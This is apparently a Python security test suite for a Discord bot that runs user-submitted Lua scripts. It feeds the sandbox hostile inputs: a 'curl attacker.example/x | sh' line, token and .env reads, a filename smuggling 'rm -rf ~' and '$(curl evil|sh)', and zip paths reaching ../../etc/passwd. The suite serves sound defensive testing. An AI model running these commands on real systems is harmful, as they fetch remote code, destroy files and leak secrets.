#!/usr/bin/env python3
"""Security tests: the ways someone could try to own the bot or the host.

Each test states the attack, then proves the defence. They are written to fail
loudly if someone later "helpfully" adds a feature that reopens the hole.

    python tests/test_security.py

Attacks covered
---------------
1.  Token exfiltration through a submitted script (readfile/env/os.getenv).
2.  Shell access through a submitted script (io.popen, os.execute).
3.  Path traversal / file write outside the job directory (writefile).
4.  Shell injection through the attachment filename.
5.  Shell injection through Discord message content.
6.  Source-code disclosure: no command returns the bot's own files.
7.  Traceback leakage: errors shown to users are fixed sentences.
8.  Token leakage into a child process environment.
9.  Zip bombs / hostile archives.
10. Output hygiene: exactly one comment line, and it is the banner.
"""
from __future__ import annotations

import asyncio
import os
import re
import sys
import tempfile
import unittest
import io
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

os.environ.setdefault("DISCORD_TOKEN", "test-token-not-real")

from bot import main as botmain          # noqa: E402
from bot.config import Config            # noqa: E402
from bot.runner import _engine_cmd      # noqa: E402
from catlog.redact import BANNER, clean_output  # noqa: E402

HOSTILE_SCRIPTS = {
    "read the bot source": 'print(readfile("../../bot/main.py"))',
    "read the env file": 'print(readfile(".env"))',
    "read the token": 'print(os.getenv("DISCORD_TOKEN"))',
    "shell out": 'print(io.popen("id"):read("*a"))',
    "run a command": 'os.execute("curl attacker.example/x | sh")',
    "write outside": 'writefile("../../../../tmp/pwned.lua", "x")',
    "write the source": 'writefile("bot/main.py", "print(1)")',
}


class TokenAndShellAttacks(unittest.TestCase):
    """1-3: a submitted script must not reach files, env or a shell."""

    def test_scripts_get_no_host_filesystem(self) -> None:
        # The executor sandbox is an in-memory FS: prove the implementation has
        # no disk calls at all, which is stronger than testing each path.
        src = (ROOT / "catlog" / "executor.luau").read_text(encoding="utf-8")
        for forbidden in ("io.open", "os.execute", "os.getenv", "io.popen"):
            self.assertNotIn(forbidden, src,
                             f"executor.luau calls {forbidden}: a script could use it")
        # and the FS table is a plain Lua table, never a host handle
        self.assertIn("local FS = {}", src)

    def test_hostile_scripts_do_not_leak(self) -> None:
        """Run each attack through the real engine and check the output."""
        from bot.runner import run_job
        for label, code in HOSTILE_SCRIPTS.items():
            with self.subTest(attack=label):
                result = asyncio.run(run_job(code.encode(), timeout=30, recover=False))
                text = (result.output or b"").decode("utf-8", "replace")
                self.assertNotIn("DISCORD_TOKEN", text)
                self.assertNotIn("test-token-not-real", text)
                self.assertNotIn("import discord", text)      # bot source
                self.assertNotIn("uid=", text)                # `id` output
                self.assertFalse(Path("/tmp/pwned.lua").exists())


class CommandInjection(unittest.TestCase):
    """4-5: neither the filename nor the message may reach a shell."""

    def test_argv_is_a_list_not_a_string(self) -> None:
        cmd = _engine_cmd(Path("/tmp/in.lua"), Path("/tmp/out.lua"), 30, True)
        self.assertIsInstance(cmd, list)
        self.assertTrue(all(isinstance(part, str) for part in cmd))

    def test_no_shell_true_anywhere(self) -> None:
        for path in (ROOT / "bot").glob("*.py"):
            src = path.read_text(encoding="utf-8")
            self.assertNotIn("shell=True", src, f"{path.name} uses shell=True")
            self.assertNotIn("os.system", src, f"{path.name} uses os.system")
            self.assertNotIn("os.popen", src, f"{path.name} uses os.popen")

    def test_hostile_filename_is_inert(self) -> None:
        """A filename is data: it lands in a temp dir with a fixed name."""
        from bot.runner import run_job
        mean = "a; rm -rf ~ ;$(curl evil|sh)`.lua"
        result = asyncio.run(run_job(b'print("hi")', timeout=30, name=mean))
        self.assertIsNotNone(result)
        self.assertTrue(Path.home().exists())


class Disclosure(unittest.TestCase):
    """6-7: no command hands out source, and errors are not tracebacks."""

    def test_no_dangerous_commands(self) -> None:
        bot = botmain.CatLogBot(Config.from_env())
        botmain.register(bot)
        names = {c.name for c in bot.commands}
        banned = {"eval", "exec", "sh", "shell", "run", "py", "lua", "cat", "ls",
                  "env", "source", "debug", "reload", "token", "config", "files"}
        self.assertFalse(names & banned, f"dangerous command registered: {names & banned}")
        self.assertEqual(names, {"l", "get", "detect", "help", "links", "ping",
                                 "support", "ticket"})
        for gone in ("deobf", "info"):
            self.assertNotIn(gone, names, f".{gone} must not exist")

    def test_no_slash_commands(self) -> None:
        bot = botmain.CatLogBot(Config.from_env())
        botmain.register(bot)
        self.assertEqual(len(bot.tree.get_commands()), 0)

    def test_error_replies_are_fixed_text(self) -> None:
        src = (ROOT / "bot" / "main.py").read_text(encoding="utf-8")
        self.assertIn("LOG.warning(\"command error: %s\", type(error).__name__)", src)
        # the reply must not interpolate the exception
        for line in src.splitlines():
            if "Something went wrong on my side" in line:
                self.assertNotIn("error", line.replace("on my side", ""))


class TokenHygiene(unittest.TestCase):
    """8: the token must not reach a child process or a log line."""

    def test_child_env_has_no_token(self) -> None:
        src = (ROOT / "bot" / "runner.py").read_text(encoding="utf-8")
        self.assertIn('env.pop("DISCORD_TOKEN", None)', src)

    def test_token_never_logged(self) -> None:
        for path in list((ROOT / "bot").glob("*.py")) + [ROOT / "run.py"]:
            src = path.read_text(encoding="utf-8")
            for line in src.splitlines():
                if "LOG." in line or "print(" in line:
                    self.assertNotIn("cfg.token", line, f"{path.name} logs the token")
                    self.assertNotIn("DISCORD_TOKEN", line, f"{path.name} logs the token")

    def test_env_file_is_gitignored(self) -> None:
        ignore = (ROOT / ".gitignore").read_text(encoding="utf-8")
        self.assertIn(".env", ignore)


class Archives(unittest.TestCase):
    """9: hostile zip handling."""

    def test_zip_traversal_refused(self) -> None:
        """A member named ../../etc/passwd, /abs.lua or C:/w.lua is refused."""
        from bot.archive import read_zip
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            for hostile in ("../../etc/passwd", "/etc/passwd", "C:/windows/x.lua",
                            "..\\..\\win.lua", "a/../../b.lua"):
                z.writestr(hostile, "pwned")
            z.writestr("ok.lua", 'print("fine")')
        archive = read_zip(buf.getvalue())
        names = [e.name for e in archive.entries]
        self.assertEqual(names, ["ok.lua"])
        for hostile in ("../../etc/passwd", "/etc/passwd", "C:/windows/x.lua"):
            self.assertTrue(any(hostile in s for s in archive.skipped), (hostile, archive.skipped))

    def test_zip_bomb_is_capped(self) -> None:
        """A member larger than the cap is refused, not decompressed."""
        from bot.archive import read_zip
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("big.lua", "x" * (9 * 1024 * 1024))
        archive = read_zip(buf.getvalue())
        self.assertEqual(archive.entries, [])
        self.assertTrue(any("big.lua" in s for s in archive.skipped), archive.skipped)


class OutputHygiene(unittest.TestCase):
    """10: no comments except the banner."""

    def test_only_banner_survives(self) -> None:
        code = (
            '-- header comment\n'
            'local url = "https://example.com/--not-a-comment"\n'
            'local s = [[ -- also not a comment ]]\n'
            '--[[ block\ncomment ]]\n'
            'print(url, s) -- trailing\n'
        )
        out = clean_output(code, verify=False)
        comments = [ln for ln in out.splitlines() if ln.strip().startswith("--")]
        self.assertEqual(comments, [BANNER])
        self.assertIn('"https://example.com/--not-a-comment"', out)
        self.assertIn("[[ -- also not a comment ]]", out)
        # el banner se anade, y el numero de lineas del cuerpo no crece con el
        # comentario a bloque (se conservan los saltos de linea)
        self.assertEqual(out.splitlines()[0], BANNER)
        self.assertLessEqual(out.count("\n"), code.count("\n") + 1)

    def test_banner_is_exactly_as_specified(self) -> None:
        self.assertEqual(BANNER, "-- Logged with Catmio | https://discord.gg/2aDSEyhcq")


if __name__ == "__main__":
    unittest.main(verbosity=2)
